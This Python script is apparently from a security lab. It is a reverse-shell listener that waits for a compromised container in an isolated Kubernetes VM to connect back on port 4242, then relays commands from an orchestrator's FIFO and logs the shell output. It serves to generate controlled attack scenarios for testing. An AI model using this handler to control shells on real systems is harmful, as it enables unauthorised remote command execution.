#!/usr/bin/env python3
"""In-lab 'attacker' listener for the RCE scenario (S2).

Runs on the Kubernetes node (inside the isolated VM). Listens for the reverse-shell connection initiated by the
compromised container, then forwards attacker commands that are written to a FIFO (so the scenario script stays
the single orchestrator and the single ground-truth writer). Everything stays inside the lab network; the
listener is the controlled stand-in for an external attacker. No external connectivity is used.

    python3 attacker_listener.py <fifo_path> <log_path> [port]

The scenario script writes one command per line to <fifo_path>; each is sent to the shell. Writing the line
"__CLOSE__" ends the session. Shell output is appended to <log_path>.
"""
import socket
import sys
import threading
import time

fifo_path, log_path = sys.argv[1], sys.argv[2]
port = int(sys.argv[3]) if len(sys.argv) > 3 else 4242

srv = socket.socket()
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("0.0.0.0", port))
srv.listen(1)
print(f"listening on 0.0.0.0:{port}", flush=True)

# Open the FIFO for reading BEFORE accepting, so the orchestrator's `exec 9>FIFO` (open-for-write) unblocks
# immediately instead of deadlocking (the write-open blocks until a reader is present).
fifo = open(fifo_path)
conn, addr = srv.accept()
print(f"reverse shell connected from {addr[0]}:{addr[1]}", flush=True)

log = open(log_path, "ab", buffering=0)


def pump():
    while True:
        try:
            data = conn.recv(4096)
        except OSError:
            break
        if not data:
            break
        log.write(data)


threading.Thread(target=pump, daemon=True).start()

for line in fifo:
    cmd = line.rstrip("\n")
    if cmd == "__CLOSE__":
        break
    conn.sendall((cmd + "\n").encode())
    time.sleep(0.2)
fifo.close()

time.sleep(1)
conn.close()
srv.close()
print("session closed", flush=True)
